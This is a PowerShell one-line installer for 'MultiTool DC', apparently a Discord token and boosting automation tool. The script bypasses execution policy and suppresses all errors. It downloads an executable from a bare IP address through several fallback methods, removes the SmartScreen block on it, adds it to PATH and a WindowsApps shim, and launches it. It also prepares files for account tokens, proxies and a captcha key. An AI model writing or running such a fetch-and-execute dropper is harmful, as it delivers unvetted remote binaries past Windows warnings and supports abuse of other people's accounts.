# ==================================================
#           MULTITOOL DC - 1-LINE INSTALLER
# ==================================================
# Windows PowerShell Quick Setup & Multi-Tier Downloader
# Run: irm https://raw.githubusercontent.com/madannxd-jpg/multitool-pc/main/install.ps1 | iex

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"

# 1. Ensure TLS 1.2 and TLS 1.3 support
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls13
} catch {
    try {
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    } catch {}
}

# 2. Bypass process execution policy
try {
    Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
} catch {}

Write-Host ""
Write-Host "==================================================" -ForegroundColor Cyan
Write-Host "          MULTITOOL DC - WINDOWS SETUP            " -ForegroundColor Cyan
Write-Host "==================================================" -ForegroundColor Cyan
Write-Host "[*] Checking system requirements and setup..." -ForegroundColor Yellow

$desktop = [Environment]::GetFolderPath("Desktop")
if (-not $desktop -or -not (Test-Path $desktop)) {
    $desktop = $HOME
}

$installDir = Join-Path $desktop "multitool"
if (-not (Test-Path $installDir)) {
    New-Item -ItemType Directory -Path $installDir -Force | Out-Null
}

$inputDir = Join-Path $installDir "input"
if (-not (Test-Path $inputDir)) {
    New-Item -ItemType Directory -Path $inputDir -Force | Out-Null
}

$exePath = Join-Path $installDir "multitool.exe"
Remove-Item -Path $exePath -Force -ErrorAction SilentlyContinue

# Download URLs: Primary Fast VPS Direct Mirror + Fallback GitHub CDN
$downloadUrls = @(
    "http://216.151.165.51:7788/download/multitool.exe",
    "https://raw.githubusercontent.com/madannxd-jpg/multitool-pc/main/multitool.exe"
)

Write-Host "[*] Downloading standalone MultiTool binary..." -ForegroundColor Blue

$downloaded = $false

# 1. Try built-in Windows curl.exe (fastest & most reliable)
if (Get-Command curl.exe -ErrorAction SilentlyContinue) {
    foreach ($url in $downloadUrls) {
        Write-Host "    Attempting download from mirror..." -ForegroundColor Gray
        & curl.exe -sL --retry 3 --connect-timeout 15 "$url" -o "$exePath"
        if ((Test-Path $exePath) -and ((Get-Item $exePath).Length -gt 1000000)) {
            $downloaded = $true
            break
        }
    }
}

# 2. Fallback to .NET WebClient with custom User-Agent
if (-not $downloaded) {
    foreach ($url in $downloadUrls) {
        try {
            Write-Host "    Connecting via WebClient..." -ForegroundColor Gray
            $wc = New-Object System.Net.WebClient
            $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
            $wc.DownloadFile($url, $exePath)
            if ((Test-Path $exePath) -and ((Get-Item $exePath).Length -gt 1000000)) {
                $downloaded = $true
                break
            }
        } catch {}
    }
}

# 3. Fallback to Invoke-WebRequest
if (-not $downloaded) {
    foreach ($url in $downloadUrls) {
        try {
            Write-Host "    Connecting via WebRequest..." -ForegroundColor Gray
            Invoke-WebRequest -Uri $url -OutFile $exePath -UserAgent "Mozilla/5.0" -UseBasicParsing -TimeoutSec 120
            if ((Test-Path $exePath) -and ((Get-Item $exePath).Length -gt 1000000)) {
                $downloaded = $true
                break
            }
        } catch {}
    }
}

# 4. Fallback to BITS
if (-not $downloaded -and (Get-Command Start-BitsTransfer -ErrorAction SilentlyContinue)) {
    foreach ($url in $downloadUrls) {
        try {
            Start-BitsTransfer -Source $url -Destination $exePath -ErrorAction SilentlyContinue
            if ((Test-Path $exePath) -and ((Get-Item $exePath).Length -gt 1000000)) {
                $downloaded = $true
                break
            }
        } catch {}
    }
}

if (-not $downloaded) {
    Write-Host ""
    Write-Host "[!] Download could not complete automatically." -ForegroundColor Red
    Write-Host "👉 You can directly download the file from here:" -ForegroundColor Yellow
    Write-Host "   http://216.151.165.51:7788/download/multitool.exe" -ForegroundColor White
    Write-Host "   Save it to: $installDir\multitool.exe" -ForegroundColor Gray
    return
}

# Unblock file if Windows SmartScreen flagged it
if (Get-Command Unblock-File -ErrorAction SilentlyContinue) {
    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
}

# Initialize input template files
$files = @(
    @{ Name = "tokens.txt"; Content = "" },
    @{ Name = "proxies.txt"; Content = "" },
    @{ Name = "boosttoken.txt"; Content = "" },
    @{ Name = "config.json"; Content = '{"keylol": ""}' }
)

foreach ($f in $files) {
    $targetPath = Join-Path $inputDir $f.Name
    if (-not (Test-Path $targetPath)) {
        Set-Content -Path $targetPath -Value $f.Content -Encoding UTF8
    }
}

# Create desktop launcher / run.bat helper
$batPath = Join-Path $installDir "run.bat"
Set-Content -Path $batPath -Value "@echo off`r`ntitle MultiTool DC`r`ncd /d `"%~dp0`"`r`nstart multitool.exe`r`nexit"

# Configure global 'multitool' command in WindowsApps (Default in Windows 10/11 PATH)
$windowsApps = Join-Path $env:LOCALAPPDATA "Microsoft\WindowsApps"
if (Test-Path $windowsApps) {
    $cmdShim = Join-Path $windowsApps "multitool.cmd"
    Set-Content -Path $cmdShim -Value "@echo off`r`ncd /d `"$installDir`"`r`nstart multitool.exe"
}

# Add to User PATH
try {
    $userPath = [Environment]::GetEnvironmentVariable("Path", "User")
    if ($userPath -notlike "*$installDir*") {
        [Environment]::SetEnvironmentVariable("Path", "$userPath;$installDir", "User")
    }
    $env:Path += ";$installDir"
} catch {}

Write-Host ""
Write-Host "==================================================" -ForegroundColor Green
Write-Host "           INSTALLATION COMPLETED! 🎉             " -ForegroundColor Green
Write-Host "==================================================" -ForegroundColor Green
Write-Host " Location: $installDir" -ForegroundColor White
Write-Host ""
Write-Host " 👉 1. Add your tokens:" -ForegroundColor Yellow
Write-Host "    $inputDir\tokens.txt" -ForegroundColor White
Write-Host ""
Write-Host " 👉 2. Put your Captcha API Key in:" -ForegroundColor Yellow
Write-Host "    $inputDir\config.json (Format: {""keylol"": ""YOUR_API_KEY""})" -ForegroundColor White
Write-Host ""
Write-Host " 👉 3. Launch MultiTool anytime by typing:" -ForegroundColor Yellow
Write-Host "    multitool" -ForegroundColor White
Write-Host "    (or double-click run.bat on your Desktop)" -ForegroundColor Gray
Write-Host "==================================================" -ForegroundColor Green
Write-Host ""

Start-Process -FilePath $exePath -WorkingDirectory $installDir
